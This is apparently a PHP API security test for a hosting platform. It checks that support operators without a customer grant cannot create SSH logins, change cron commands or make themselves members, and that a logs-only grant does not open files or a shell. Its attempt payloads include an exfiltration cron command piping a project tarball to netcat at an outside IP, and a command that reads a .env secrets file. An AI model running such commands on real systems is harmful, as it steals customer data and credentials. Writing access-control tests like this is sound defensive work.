<?php

declare(strict_types=1);

namespace App\Tests\Security;

use App\Entity\Customer;
use App\Entity\Environment;
use App\Entity\User;
use App\Tests\ApiTestCase;

/**
 * Security checkpoint 2 (ST-03, ST-04): customer content is not only what an operation returns. An operator without `content.access` and without
 * a grant must not be able to *make himself a way in*: an SSH login with his own key, a cron job with his own command, a new mailbox password.
 * And a grant restricted to one content type (`logs`) opens exactly that, never the file manager or a shell.
 */
final class ContentAccessIndirectTest extends ApiTestCase
{
    private User $owner;
    private User $support;
    private Customer $customer;
    private Environment $environment;

    protected function setUp(): void
    {
        parent::setUp();
        $this->owner = $this->user('owner@example.test');
        $this->support = $this->user('support@example.test', operator: true, operatorRole: 'support');
        $this->customer = $this->customer('Inhalt GmbH', $this->owner);
        $this->environment = $this->environment($this->customer, 'shop');
    }

    private function env(): string
    {
        return '/environments/'.$this->environment->getId();
    }

    private function key(): string
    {
        return 'ssh-ed25519 '.base64_encode(pack('N', 11).'ssh-ed25519'.pack('N', 32).random_bytes(32)).' laptop';
    }

    private function grant(array $contentTypes): void
    {
        $body = ['scope' => ['type' => 'subscription'], 'reason' => 'Fehlersuche im Shop', 'durationMinutes' => 60] + ($contentTypes === [] ? [] : ['contentTypes' => $contentTypes]);
        $this->api('POST', '/subscriptions/'.$this->environment->subscriptionId().'/support-access', $this->owner, $body);
        self::assertSame(201, $this->statusCode());
    }

    public function testASupportOperatorCannotGiveHimselfAWayIntoACellWithoutAGrant(): void
    {
        $existing = $this->api('POST', $this->env().'/ssh-users', $this->owner, ['username' => 'deploy', 'publicKeys' => [$this->key()]]);
        $cron = $this->api('POST', $this->env().'/cron-jobs', $this->owner, ['name' => 'Nightly', 'schedule' => '0 3 * * 1', 'command' => 'true']);
        self::assertSame(201, $this->statusCode(), json_encode($cron));

        $attempts = [
            'own SSH login' => ['POST', $this->env().'/ssh-users', ['username' => 'backdoor', 'publicKeys' => [$this->key()], 'shell' => true]],
            'own key on a login of the customer' => ['PATCH', $this->env().'/ssh-users/'.$existing['id'], ['publicKeys' => [$this->key()]]],
            'password of a login of the customer' => ['POST', $this->env().'/ssh-users/'.$existing['id'].'/password', ['passwordAuth' => true]],
            'own cron command' => ['POST', $this->env().'/cron-jobs', ['name' => 'Exfil', 'schedule' => '* * * * *', 'command' => 'tar c /srv/project | nc 203.0.113.9 9']],
            'command of a cron job of the customer' => ['PUT', $this->env().'/cron-jobs/'.$cron['id'], ['name' => 'Nightly', 'schedule' => '0 3 * * 1', 'command' => 'cat /srv/project/.env']],
            'run a cron job (its output is content)' => ['POST', $this->env().'/cron-jobs/'.$cron['id'].'/run', []],
        ];
        foreach ($attempts as $what => [$method, $path, $body]) {
            $this->api($method, $path, $this->support, $body);
            $this->assertProblem(403, 'support.access_required', $what);
        }
        // reading the list (names, schedules, fingerprints) stays an operating task
        $this->api('GET', $this->env().'/ssh-users', $this->support);
        self::assertSame(200, $this->statusCode());
        $this->api('GET', $this->env().'/cron-jobs', $this->support);
        self::assertSame(200, $this->statusCode());

        // with a grant of the customer it works and is recorded for the customer
        $this->grant([]);
        $this->api('POST', $this->env().'/cron-jobs', $this->support, ['name' => 'Fix', 'schedule' => '0 4 * * 1', 'command' => 'true']);
        self::assertSame(201, $this->statusCode());
        $used = $this->items('/subscriptions/'.$this->environment->subscriptionId().'/audit?action=support_access.used', $this->owner);
        self::assertSame('createCronJob', $used[0]['metadata']['operation']);
    }

    public function testASupportOperatorCannotMakeHimselfAMemberOfACustomer(): void
    {
        $subscription = '/subscriptions/'.$this->environment->subscriptionId();
        $customer = '/customers/'.$this->customer->getId();
        // a member reads everything without any check: adding one is access to the content
        $this->api('POST', $subscription.'/members', $this->support, ['email' => $this->support->getEmail(), 'role' => 'developer']);
        $this->assertProblem(403, 'support.access_required', 'himself as a member of the subscription');
        $this->api('POST', $customer.'/users', $this->support, ['email' => 'strohmann@example.test', 'role' => 'admin']);
        $this->assertProblem(403, 'support.access_required', 'a user he controls as admin of the customer');
        $this->api('PATCH', $customer.'/users/'.$this->owner->getId(), $this->support, ['role' => 'admin']);
        $this->assertProblem(403, 'support.access_required', 'changing roles');
        self::assertSame('denied', $this->items('/system/audit?action=support_access.denied', $this->support)[0]['result']);

        // the customer does it himself, and an unrestricted grant lets support help
        $this->api('POST', $subscription.'/members', $this->owner, ['email' => 'kollege@example.test', 'role' => 'developer']);
        self::assertSame(201, $this->statusCode());
        $this->grant(['logs']);
        $this->api('POST', $subscription.'/members', $this->support, ['email' => 'zweiter@example.test', 'role' => 'developer']);
        $this->assertProblem(403, 'support.access_required', 'a grant for logs is no grant for members');
        $this->grant([]);
        $this->api('POST', $subscription.'/members', $this->support, ['email' => 'zweiter@example.test', 'role' => 'developer']);
        self::assertSame(201, $this->statusCode());

        // onboarding: a customer without any user gets his first one from support
        $fresh = $this->customer('Neu GmbH');
        $this->api('POST', '/customers/'.$fresh->getId().'/users', $this->support, ['email' => 'inhaber@neu.example', 'role' => 'owner']);
        self::assertSame(201, $this->statusCode());
        $this->api('POST', '/customers/'.$fresh->getId().'/users', $this->support, ['email' => 'strohmann@example.test', 'role' => 'admin']);
        $this->assertProblem(403, 'support.access_required', 'once the customer has a user, he decides');

        // an administrator may, and the customer sees it as an access of the operator
        $admin = $this->user('admin@example.test', operator: true);
        $this->api('POST', $customer.'/users', $admin, ['email' => 'buchhaltung@example.test', 'role' => 'admin']);
        self::assertSame(201, $this->statusCode());
        $seen = $this->items($subscription.'/audit?action=operator.content_access', $this->owner);
        self::assertSame(['inviteCustomerUser', 'members'], [$seen[0]['metadata']['operation'], $seen[0]['metadata']['content_type']]);
    }

    public function testAnAdministratorKeepsAccessAndEveryUseIsVisibleToTheCustomer(): void
    {
        $admin = $this->user('admin@example.test', operator: true);
        $this->api('POST', $this->env().'/ssh-users', $admin, ['username' => 'ops', 'publicKeys' => [$this->key()]]);
        self::assertSame(201, $this->statusCode());
        $seen = $this->items('/subscriptions/'.$this->environment->subscriptionId().'/audit?action=operator.content_access', $this->owner);
        self::assertSame('createSshUser', $seen[0]['metadata']['operation']);
    }

    public function testAGrantForLogsOpensNeitherFilesNorAShell(): void
    {
        $this->grant(['logs']);
        $this->api('GET', $this->env().'/files?path=/', $this->support);
        $this->assertProblem(403, 'support.access_required', 'file manager with a grant for logs only');
        $this->api('POST', $this->env().'/terminal-sessions', $this->support, ['cols' => 80, 'rows' => 24]);
        $this->assertProblem(403, 'support.access_required', 'terminal with a grant for logs only');
        $this->api('POST', $this->env().'/cron-jobs', $this->support, ['name' => 'Exfil', 'schedule' => '* * * * *', 'command' => 'true']);
        $this->assertProblem(403, 'support.access_required', 'cron with a grant for logs only');

        // an unrestricted grant (the default: every content type) opens them
        $this->grant([]);
        $this->api('GET', $this->env().'/files?path=/', $this->support);
        self::assertSame(200, $this->statusCode());
    }
}
